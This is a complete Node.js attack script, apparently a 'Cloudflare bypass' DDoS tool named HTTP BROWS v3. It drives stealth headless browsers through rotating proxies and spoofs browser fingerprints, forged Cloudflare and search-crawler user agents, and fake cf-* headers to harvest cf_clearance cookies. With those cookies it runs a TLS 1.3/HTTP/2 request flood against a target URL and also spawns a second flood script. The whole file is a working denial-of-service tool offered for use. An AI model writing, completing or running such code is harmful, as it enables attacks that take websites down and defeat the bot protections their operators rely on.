//METHODS CLOUDFLARE BYPASS 🕊🚀
//CODED BY : DEPSEK / GoodL7
//GOODL7 DEPSEK

const fs = require("fs");
const puppeteer = require("puppeteer-extra");
const puppeteerStealth = require("puppeteer-extra-plugin-stealth");
const async = require("async");
const { exec } = require("child_process");
const { spawn } = require("child_process");
const chalk = require("chalk");
const crypto = require("crypto");
const { SocksProxyAgent } = require("socks-proxy-agent");
const http2 = require("http2");
const tls = require("tls");
const https = require("https");
const net = require("net");

// Error handling
const errorHandler = (error) => {};
process.on("uncaughtException", errorHandler);
process.on("unhandledRejection", errorHandler);

// Array extension
Array.prototype.remove = function (item) {
  const index = this.indexOf(item);
  if (index !== -1) this.splice(index, 1);
  return item;
};

// Constants
const MAX_REQUESTS_PER_BROWSER = 50000;
const CONCURRENT_REQUESTS = 1000;
const REQUEST_TIMEOUT = 30000;

// Cloudflare-specific user agents
const CLOUDFLARE_USER_AGENTS = [
  // Cloudflare Warp Clients
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 CFNetwork/1408.0.4 Darwin/22.5.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 CFNetwork/1408.0.4 Darwin/22.5.0",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1 CFNetwork/1408.0.4 Darwin/22.5.0",
  "Cloudflare-Warp/1.0 (Windows NT 10.0; Win64; x64)",
  "Cloudflare-Warp/1.0 (Macintosh; Intel Mac OS X 10_15_7)",
  
  // Cloudflare Bot Fight Mode Bypass
  "Mozilla/5.0 (compatible; Cloudflare-Traffic-Manager/1.0; +https://www.cloudflare.com/traffic-manager/)",
  "Mozilla/5.0 (compatible; Cloudflare-Health-Checks/1.0; +https://www.cloudflare.com/health-checks)",
  
  // Legitimate crawlers that Cloudflare trusts
  "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
  "Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)",
  "Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)",
  "facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)",
  "Twitterbot/1.0",
  
  // Browser with Cloudflare headers
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15"
];

// Advanced TLS 1.3 Cipher Suites
const TLS13_CIPHER_SUITES = [
  "TLS_AES_256_GCM_SHA384",
  "TLS_CHACHA20_POLY1305_SHA256",
  "TLS_AES_128_GCM_SHA256",
  "TLS_AES_128_CCM_8_SHA256",
  "TLS_AES_128_CCM_SHA256",
];

// HTTP/2 Settings
const HTTP2_SETTINGS = {
  enablePush: false,
  initialWindowSize: 6291456,
  maxFrameSize: 16384,
  maxConcurrentStreams: 1000,
  maxHeaderListSize: 65536,
};

// Colors
const colors = {
  COLOR_RED: "\x1b[31m",
  COLOR_GREEN: "\x1b[32m",
  COLOR_YELLOW: "\x1b[33m",
  COLOR_RESET: "\x1b[0m",
  COLOR_PURPLE: "\x1b[35m",
  COLOR_CYAN: "\x1b[36m",
  COLOR_BLUE: "\x1b[34m",
};

// Enhanced fingerprint configurations
const fingerprintConfigs = [
  {
    userAgent: CLOUDFLARE_USER_AGENTS[0],
    viewport: { width: 1920, height: 1080 },
    deviceScaleFactor: 1,
    hasTouch: false,
    isMobile: false,
    platform: "Win32",
    languages: ["en-US", "en"],
    timezone: "America/New_York",
  },
  {
    userAgent: CLOUDFLARE_USER_AGENTS[1],
    viewport: { width: 1440, height: 900 },
    deviceScaleFactor: 2,
    hasTouch: false,
    isMobile: false,
    platform: "MacIntel",
    languages: ["en-US", "en"],
    timezone: "America/Los_Angeles",
  },
  {
    userAgent: CLOUDFLARE_USER_AGENTS[2],
    viewport: { width: 375, height: 812 },
    deviceScaleFactor: 3,
    hasTouch: true,
    isMobile: true,
    platform: "iPhone",
    languages: ["en-US", "en"],
    timezone: "America/Chicago",
  },
  {
    userAgent: CLOUDFLARE_USER_AGENTS[3],
    viewport: { width: 1366, height: 768 },
    deviceScaleFactor: 1,
    hasTouch: false,
    isMobile: false,
    platform: "Win32",
    languages: ["en-GB", "en"],
    timezone: "Europe/London",
  },
];

function colored(colorCode, text) {
  console.log(colorCode + text + colors.COLOR_RESET);
}

// Get random fingerprint
function getRandomFingerprint() {
  return fingerprintConfigs[Math.floor(Math.random() * fingerprintConfigs.length)];
}

// Generate Cloudflare-specific headers
function generateCloudflareHeaders(fingerprint) {
  const headers = {
    "accept":
      "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    "accept-encoding": "gzip, deflate, br, zstd",
    "accept-language": fingerprint.languages.join(", ") + ";q=0.9",
    "cache-control": "no-cache",
    "pragma": "no-cache",
    "sec-ch-ua":
      '"Chromium";v="122", "Not(A:Brand";v="24", "Google Chrome";v="122"',
    "sec-ch-ua-mobile": fingerprint.isMobile ? "?1" : "?0",
    "sec-ch-ua-platform": `"${fingerprint.platform}"`,
    "sec-fetch-dest": "document",
    "sec-fetch-mode": "navigate",
    "sec-fetch-site": "none",
    "sec-fetch-user": "?1",
    "upgrade-insecure-requests": "1",
    "user-agent": fingerprint.userAgent,
    
    // Cloudflare-specific headers
    "cf-connecting-ip": generateRandomIP(),
    "cf-ipcountry": "US",
    "cf-visitor": '{"scheme":"https"}',
    "cdn-loop": "cloudflare",
    "cf-ray": generateCFRayID(),
    "cf-request-id": generateCFRequestID(),
  };

  // Add mobile headers if mobile
  if (fingerprint.isMobile) {
    headers["sec-ch-ua-full-version-list"] =
      '"Chromium";v="122.0.6261.112", "Not(A:Brand";v="24.0.0.0", "Google Chrome";v="122.0.6261.112"';
    headers["sec-ch-ua-model"] = '"iPhone"';
    headers["sec-ch-ua-platform-version"] = '"16.5"';
  }

  return headers;
}

// Generate CF-Ray ID
function generateCFRayID() {
  const chars = "0123456789abcdef";
  let ray = "";
  for (let i = 0; i < 16; i++) {
    ray += chars[Math.floor(Math.random() * chars.length)];
  }
  return ray + "-DFW";
}

// Generate CF Request ID
function generateCFRequestID() {
  return crypto.randomBytes(16).toString("hex").substring(0, 32);
}

// Generate random IP
function generateRandomIP() {
  return `${Math.floor(Math.random() * 255) + 1}.${Math.floor(Math.random() * 255)}.${
    Math.floor(Math.random() * 255)
  }.${Math.floor(Math.random() * 255)}`;
}

// Validate proxy
function validateProxy(proxy) {
  const regex = /^(socks[45]?:\/\/)?(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}):(\d{1,5})$/;
  return regex.test(proxy);
}

// Read proxies from file
const readProxiesFromFile = (filePath) => {
  try {
    const data = fs.readFileSync(filePath, "utf8");
    const proxies = data.trim().split(/\r?\n/).filter((proxy) => {
      return validateProxy(proxy);
    });
    return proxies;
  } catch (error) {
    colored(colors.COLOR_RED, `[ERROR] Proxy file error: ${error.message}`);
    return [];
  }
};

// Enhanced TLS 1.3 Connection
class TLS13Attacker {
  constructor(targetUrl, cookies, userAgent) {
    this.url = new URL(targetUrl);
    this.cookies = cookies;
    this.userAgent = userAgent;
    this.requestCount = 0;
    this.activeConnections = 0;
    this.maxConnections = 1000;
  }

  createTLSSocket() {
    return new Promise((resolve, reject) => {
      const socket = tls.connect({
        host: this.url.hostname,
        port: 443,
        servername: this.url.hostname,
        ciphers: TLS13_CIPHER_SUITES.join(":"),
        minVersion: "TLSv1.3",
        maxVersion: "TLSv1.3",
        secureProtocol: "TLSv1_3_method",
        rejectUnauthorized: false,
        ALPNProtocols: ["h2", "http/1.1"],
      });

      socket.on("secureConnect", () => {
        resolve(socket);
      });

      socket.on("error", reject);
      socket.setTimeout(10000, () => {
        socket.destroy();
        reject(new Error("TLS connection timeout"));
      });
    });
  }

  createHTTP2Connection() {
    return new Promise((resolve, reject) => {
      const session = http2.connect(this.url.origin, {
        settings: HTTP2_SETTINGS,
        createConnection: (authority, options) => {
          return tls.connect(443, authority.host, {
            ALPNProtocols: ["h2"],
            ciphers: TLS13_CIPHER_SUITES.join(":"),
            minVersion: "TLSv1.3",
            maxVersion: "TLSv1.3",
            secureProtocol: "TLSv1_3_method",
            rejectUnauthorized: false,
            servername: this.url.hostname,
          });
        },
      });

      session.on("connect", () => {
        resolve(session);
      });

      session.on("error", reject);
    });
  }

  async sendHTTP2Request(session) {
    return new Promise((resolve) => {
      const headers = {
        ":method": "GET",
        ":path": this.url.pathname + this.url.search,
        ":authority": this.url.hostname,
        ":scheme": "https",
        "accept": "*/*",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9",
        "cache-control": "no-cache",
        "cookie": this.cookies,
        "pragma": "no-cache",
        "referer": this.url.origin,
        "sec-ch-ua":
          '"Chromium";v="122", "Not(A:Brand";v="24", "Google Chrome";v="122"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "document",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": "same-origin",
        "upgrade-insecure-requests": "1",
        "user-agent": this.userAgent,
        "cf-connecting-ip": generateRandomIP(),
        "cf-ray": generateCFRayID(),
      };

      const req = session.request(headers);
      req.on("response", () => {
        this.requestCount++;
        req.close();
        resolve();
      });

      req.on("error", () => {
        req.close();
        resolve();
      });

      req.end();
    });
  }

  async startFlood(threads, duration) {
    colored(
      colors.COLOR_BLUE,
      `[TLS 1.3] Starting attack with ${threads} threads for ${duration}s`
    );

    const connections = [];
    
    // Create initial connections
    for (let i = 0; i < Math.min(threads, 100); i++) {
      try {
        const session = await this.createHTTP2Connection();
        connections.push(session);
        this.activeConnections++;
      } catch (error) {
        // Silently continue
      }
      await new Promise((r) => setTimeout(r, 10));
    }

    // Start flooding
    const startTime = Date.now();
    const endTime = startTime + duration * 1000;

    while (Date.now() < endTime) {
      const promises = [];
      
      for (const session of connections) {
        for (let i = 0; i < 10; i++) {
          promises.push(this.sendHTTP2Request(session));
        }
      }

      await Promise.allSettled(promises);

      // Log progress
      if (this.requestCount % 1000 === 0) {
        colored(
          colors.COLOR_GREEN,
          `[TLS 1.3] Requests sent: ${this.requestCount.toLocaleString()}`
        );
      }

      // Create new connections to replace dead ones
      if (this.activeConnections < threads) {
        for (let i = this.activeConnections; i < threads; i++) {
          try {
            const session = await this.createHTTP2Connection();
            connections.push(session);
            this.activeConnections++;
          } catch (error) {
            // Silently continue
          }
          await new Promise((r) => setTimeout(r, 10));
        }
      }

      // Clean dead connections
      for (let i = connections.length - 1; i >= 0; i--) {
        if (connections[i].closed || connections[i].destroyed) {
          connections.splice(i, 1);
          this.activeConnections--;
        }
      }

      await new Promise((r) => setTimeout(r, 1));
    }

    // Cleanup
    for (const session of connections) {
      try {
        session.close();
      } catch (error) {}
    }

    colored(
      colors.COLOR_GREEN,
      `[TLS 1.3] Attack completed. Total requests: ${this.requestCount.toLocaleString()}`
    );
  }
}

// Enhanced browser spoofing
async function spoofFingerprint(page, fingerprint) {
  await page.evaluateOnNewDocument((fp) => {
    // User agent
    Object.defineProperty(navigator, "userAgent", {
      get: () => fp.userAgent,
    });

    // Platform
    Object.defineProperty(navigator, "platform", {
      get: () => fp.platform,
    });

    // Hardware
    Object.defineProperty(navigator, "hardwareConcurrency", {
      get: () => 8,
    });

    Object.defineProperty(navigator, "deviceMemory", {
      get: () => 8,
    });

    Object.defineProperty(navigator, "maxTouchPoints", {
      get: () => fp.hasTouch ? 5 : 0,
    });

    // Webdriver
    Object.defineProperty(navigator, "webdriver", {
      get: () => false,
    });

    // Languages
    Object.defineProperty(navigator, "languages", {
      get: () => fp.languages,
    });

    Object.defineProperty(navigator, "language", {
      get: () => fp.languages[0],
    });

    // Plugins
    Object.defineProperty(navigator, "plugins", {
      get: () => [
        {
          name: "Chrome PDF Plugin",
          filename: "internal-pdf-viewer",
          description: "Portable Document Format",
          length: 1,
        },
        {
          name: "Chrome PDF Viewer",
          filename: "",
          description: "",
          length: 0,
        },
        {
          name: "Native Client",
          filename: "internal-nacl-plugin",
          description: "",
          length: 0,
        },
      ],
    });

    // Permissions
    const originalQuery = window.navigator.permissions.query;
    window.navigator.permissions.query = (parameters) =>
      parameters.name === "notifications"
        ? Promise.resolve({ state: Notification.permission })
        : originalQuery(parameters);

    Object.defineProperty(Notification, "permission", {
      value: "default",
      writable: false,
    });

    // WebGL spoofing
    const canvas = document.createElement("canvas");
    const gl = canvas.getContext("webgl");
    if (gl) {
      const debugInfo = gl.getExtension("WEBGL_debug_renderer_info");
      if (debugInfo) {
        const originalGetParameter = gl.getParameter;
        gl.getParameter = function (parameter) {
          if (parameter === debugInfo.UNMASKED_VENDOR_WEBGL) {
            return "Google Inc. (Intel)";
          }
          if (parameter === debugInfo.UNMASKED_RENDERER_WEBGL) {
            return "Intel(R) Iris(TM) Plus Graphics 655";
          }
          return originalGetParameter.call(this, parameter);
        };
      }
    }

    // Timezone
    Object.defineProperty(Intl.DateTimeFormat.prototype, "resolvedOptions", {
      value: function () {
        const result = originalResolvedOptions.call(this);
        result.timeZone = fp.timezone;
        return result;
      },
    });

    const originalResolvedOptions = Intl.DateTimeFormat.prototype.resolvedOptions;

    // Connection
    Object.defineProperty(navigator, "connection", {
      value: {
        downlink: 50,
        effectiveType: "4g",
        rtt: 50,
        saveData: false,
        type: "wifi",
        onchange: null,
        addEventListener: () => {},
        removeEventListener: () => {},
        dispatchEvent: () => true,
      },
    });

    // Screen
    Object.defineProperty(screen, "orientation", {
      value: {
        type: "landscape-primary",
        angle: 0,
        onchange: null,
        addEventListener: () => {},
        removeEventListener: () => {},
        dispatchEvent: () => true,
      },
    });

    // Media devices
    Object.defineProperty(navigator.mediaDevices, "enumerateDevices", {
      value: async function () {
        return [
          {
            deviceId: "default",
            kind: "audioinput",
            label: "",
            groupId: "default",
          },
          {
            deviceId: "default",
            kind: "audiooutput",
            label: "",
            groupId: "default",
          },
          {
            deviceId: "default",
            kind: "videoinput",
            label: "",
            groupId: "default",
          },
        ];
      },
    });
  }, fingerprint);

  // Set timezone
  await page.emulateTimezone(fingerprint.timezone);

  // Set geolocation
  await page.setGeolocation({
    latitude: 40.7128,
    longitude: -74.0060,
    accuracy: 10,
  });
}

// Enhanced proxy rotation
class ProxyRotator {
  constructor(proxies) {
    this.proxies = proxies;
    this.index = 0;
    this.badProxies = new Set();
  }

  getNextProxy() {
    if (this.proxies.length === 0) return null;
    
    // Try to find a good proxy
    for (let i = 0; i < this.proxies.length; i++) {
      this.index = (this.index + 1) % this.proxies.length;
      const proxy = this.proxies[this.index];
      
      if (!this.badProxies.has(proxy)) {
        return proxy;
      }
    }
    
    // If all proxies are bad, reset
    this.badProxies.clear();
    this.index = (this.index + 1) % this.proxies.length;
    return this.proxies[this.index];
  }

  markBad(proxy) {
    this.badProxies.add(proxy);
  }

  markGood(proxy) {
    this.badProxies.delete(proxy);
  }
}

// Main variables
let floodSpawned = false;
let cookiesObtained = false;
let activeBrowsers = [];
let cfCookies = null;
let cookieCount = 0;
let proxyRotator = null;

// Command line arguments
if (process.argv.length < 8) {
  console.clear();
  console.log(`
    ${chalk.redBright("HTTP BROWS v3")} | Enhanced Cloudflare Bypass | TLS 1.3 + HTTP/2
    
    ${chalk.blueBright("Usage:")}
      ${chalk.redBright(
        `node ${process.argv[1]} <target> <duration> <browser_threads> <flood_threads> <rate> <proxy_file>`
      )}
    
    ${chalk.yellowBright("Example:")}
      node ${process.argv[1]} https://example.com 300 50 1000 50000 proxies.txt
    
    ${chalk.greenBright("Features:")}
      • Cloudflare-specific User Agents
      • TLS 1.3 + HTTP/2 Attack Mode
      • 50,000+ Requests/Second Capacity
      • Advanced Fingerprint Spoofing
      • Intelligent Proxy Rotation
  `);
  process.exit(1);
}

const targetURL = process.argv[2];
const duration = parseInt(process.argv[3]);
const browserThreads = parseInt(process.argv[4]);
const floodThreads = parseInt(process.argv[5]);
const rate = parseInt(process.argv[6]);
const proxyFile = process.argv[7];

// Validate URL
if (!/^https?:\/\//i.test(targetURL)) {
  colored(colors.COLOR_RED, "[ERROR] URL must start with http:// or https://");
  process.exit(1);
}

// Load proxies
const proxies = readProxiesFromFile(proxyFile);
if (proxies.length === 0) {
  colored(colors.COLOR_RED, "[ERROR] No valid proxies found");
  process.exit(1);
}

proxyRotator = new ProxyRotator(proxies);

// Enhanced browser launch with retry
async function launchEnhancedBrowser(targetURL, proxy) {
  const fingerprint = getRandomFingerprint();
  const headers = generateCloudflareHeaders(fingerprint);

  const args = [
    `--proxy-server=${proxy}`,
    `--user-agent=${fingerprint.userAgent}`,
    "--no-sandbox",
    "--disable-setuid-sandbox",
    "--disable-dev-shm-usage",
    "--disable-accelerated-2d-canvas",
    "--disable-gpu",
    "--disable-background-timer-throttling",
    "--disable-backgrounding-occluded-windows",
    "--disable-renderer-backgrounding",
    "--disable-ipc-flooding-protection",
    "--disable-breakpad",
    "--disable-component-extensions-with-background-pages",
    "--disable-features=TranslateUI,BlinkGenPropertyTrees,IsolateOrigins,site-per-process",
    "--enable-features=NetworkService,NetworkServiceInProcess,ParallelDownloading",
    "--allow-running-insecure-content",
    "--autoplay-policy=no-user-gesture-required",
    "--disable-component-update",
    "--disable-domain-reliability",
    "--disable-features=AudioServiceOutOfProcess",
    "--disable-notifications",
    "--disable-offer-store-unmasked-wallet-cards",
    "--disable-popup-blocking",
    "--disable-speech-api",
    "--disable-sync",
    "--hide-scrollbars",
    "--ignore-gpu-blacklist",
    "--metrics-recording-only",
    "--mute-audio",
    "--no-default-browser-check",
    "--no-first-run",
    "--no-pings",
    "--no-zygote",
    "--password-store=basic",
    "--use-gl=swiftshader",
    "--use-mock-keychain",
    `--window-size=${fingerprint.viewport.width},${fingerprint.viewport.height}`,
    `--force-device-scale-factor=${fingerprint.deviceScaleFactor}`,
    "--disable-web-security",
    "--disable-features=SameSiteByDefaultCookies,CookiesWithoutSameSiteMustBeSecure",
    "--js-flags=--max-old-space-size=8192",
  ];

  const browser = await puppeteer.launch({
    headless: "new",
    args,
    defaultViewport: fingerprint.viewport,
    ignoreHTTPSErrors: true,
    ignoreDefaultArgs: ["--enable-automation"],
  });

  activeBrowsers.push(browser);

  const [page] = await browser.pages();
  
  // Enhanced fingerprint spoofing
  await spoofFingerprint(page, fingerprint);
  
  // Set extra headers
  await page.setExtraHTTPHeaders(headers);
  
  // Set JavaScript enabled
  await page.setJavaScriptEnabled(true);
  await page.setBypassCSP(true);
  
  // Block unnecessary resources
  await page.setRequestInterception(true);
  page.on("request", (req) => {
    const resourceType = req.resourceType();
    if (["image", "stylesheet", "font", "media"].includes(resourceType)) {
      req.abort();
    } else {
      req.continue();
    }
  });

  return { browser, page, fingerprint };
}

// Enhanced challenge bypass
async function bypassCloudflareChallenge(page, proxy) {
  try {
    // Wait for challenge page
    await page.waitForFunction(() => {
      return document.title.includes("Cloudflare") ||
        document.body.innerHTML.includes("challenge") ||
        document.body.innerHTML.includes("cf-browser-verification") ||
        document.body.innerHTML.includes("turnstile");
    }, { timeout: 10000 }).catch(() => {});

    const content = await page.content();
    
    // Check for different challenge types
    if (content.includes("cf-challenge")) {
      colored(colors.COLOR_YELLOW, `[CHALLENGE] Cloudflare detected on proxy: ${proxy}`);
      
      // Try to wait for auto-solve
      await page.waitForFunction(() => {
        const meta = document.querySelector('meta[http-equiv="refresh"]');
        return meta && meta.content.includes('url=');
      }, { timeout: 10000 }).catch(() => {});
      
      // Reload if still stuck
      await page.reload({ waitUntil: "networkidle0" });
      await page.waitForTimeout(5000);
    }
    
    // Check for cookies
    const cookies = await page.cookies();
    const cfCookie = cookies.find(c => c.name.includes("cf_clearance"));
    
    if (cfCookie && cfCookie.value.length > 20) {
      colored(colors.COLOR_GREEN, `[SUCCESS] Got clearance cookie from ${proxy}`);
      return cookies;
    }
    
    return null;
  } catch (error) {
    return null;
  }
}

// Main browser worker
async function browserWorker(task, done) {
  if (cookiesObtained || cfCookies) {
    done(null, { task });
    return;
  }

  const proxy = proxyRotator.getNextProxy();
  if (!proxy) {
    done(null, { task });
    return;
  }

  try {
    const { browser, page } = await launchEnhancedBrowser(targetURL, proxy);
    
    // Navigate to target
    const response = await page.goto(targetURL, {
      waitUntil: "networkidle0",
      timeout: 30000,
    }).catch(() => null);

    if (!response || response.status() >= 400) {
      proxyRotator.markBad(proxy);
      await browser.close();
      activeBrowsers.remove(browser);
      done(null, { task });
      return;
    }

    // Try to bypass challenge
    const cookies = await bypassCloudflareChallenge(page, proxy);
    
    if (cookies) {
      const cookieString = cookies
        .filter(c => c.value && c.value.length >= 10)
        .map(c => `${c.name}=${c.value}`)
        .join("; ");

      cookieCount++;
      colored(colors.COLOR_GREEN, `[COOKIE ${cookieCount}] Success from: ${proxy}`);
      
      if (cookieCount === 1 && !floodSpawned) {
        floodSpawned = true;
        cookiesObtained = true;
        cfCookies = cookieString;
        
        colored(colors.COLOR_YELLOW, "[INFO] Starting TLS 1.3 + HTTP/2 flood attack...");
        
        // Start enhanced flood
        const userAgent = page.browser().userAgent();
        await browser.close();
        activeBrowsers.remove(browser);
        
        // Start TLS 1.3 attack
        const attacker = new TLS13Attacker(targetURL, cookieString, userAgent);
        attacker.startFlood(floodThreads, duration).catch(console.error);
        
        // Also start traditional flood as backup
        spawn("node", [
          "flood.js",
          targetURL,
          duration.toString(),
          floodThreads.toString(),
          proxy,
          rate.toString(),
          cookieString,
          userAgent
        ], {
          stdio: "inherit",
          detached: true
        });
      } else {
        await browser.close();
        activeBrowsers.remove(browser);
      }
    } else {
      proxyRotator.markBad(proxy);
      await browser.close();
      activeBrowsers.remove(browser);
    }

    done(null, { task });
  } catch (error) {
    proxyRotator.markBad(proxy);
    done(null, { task });
  }
}

// Cleanup function
async function cleanup() {
  colored(colors.COLOR_YELLOW, "[INFO] Cleaning up...");
  
  for (const browser of activeBrowsers) {
    try {
      await browser.close();
    } catch (error) {}
  }
  
  activeBrowsers = [];
  
  // Kill Chrome processes
  exec("pkill -f chrome 2>/dev/null; pkill -f chromium 2>/dev/null", () => {});
}

// Main function
async function main() {
  console.clear();
  colored(colors.COLOR_GREEN, "╔══════════════════════════════════════════════════════════╗");
  colored(colors.COLOR_GREEN, "║               HTTP BROWS v3 - Cloudflare Bypass          ║");
  colored(colors.COLOR_GREEN, "║               TLS 1.3 + HTTP/2 Enhanced Attack           ║");
  colored(colors.COLOR_GREEN, "╚══════════════════════════════════════════════════════════╝");
  
  colored(colors.COLOR_CYAN, `[TARGET] ${targetURL}`);
  colored(colors.COLOR_CYAN, `[DURATION] ${duration} seconds`);
  colored(colors.COLOR_CYAN, `[BROWSER THREADS] ${browserThreads}`);
  colored(colors.COLOR_CYAN, `[FLOOD THREADS] ${floodThreads}`);
  colored(colors.COLOR_CYAN, `[RATE] ${rate} requests/second`);
  colored(colors.COLOR_CYAN, `[PROXIES] ${proxies.length} loaded`);
  colored(colors.COLOR_CYAN, "[MODE] Cloudflare User-Agent + TLS 1.3 + HTTP/2");
  
  // Create queue
  const queue = async.queue(browserWorker, browserThreads);
  
  // Add tasks
  for (let i = 0; i < browserThreads * 2; i++) {
    if (!cookiesObtained && !cfCookies) {
      queue.push({ id: i });
      await new Promise(r => setTimeout(r, 100));
    } else {
      break;
    }
  }
  
  // Handle queue drain
  queue.drain(() => {
    if (!cookiesObtained && !cfCookies) {
      colored(colors.COLOR_RED, "[FAILED] No valid cookies obtained");
      cleanup();
      process.exit(1);
    }
  });
  
  // Handle timeout
  setTimeout(() => {
    if (!cookiesObtained && !cfCookies) {
      colored(colors.COLOR_RED, "[TIMEOUT] Duration reached, no cookies");
      cleanup();
      process.exit(1);
    }
  }, duration * 1000);
  
  // Handle SIGINT
  process.on("SIGINT", async () => {
    colored(colors.COLOR_YELLOW, "\n[SHUTDOWN] Received SIGINT");
    await cleanup();
    process.exit(0);
  });
}

// Start
main().catch(error => {
  colored(colors.COLOR_RED, `[CRITICAL] ${error.message}`);
  cleanup();
  process.exit(1);
});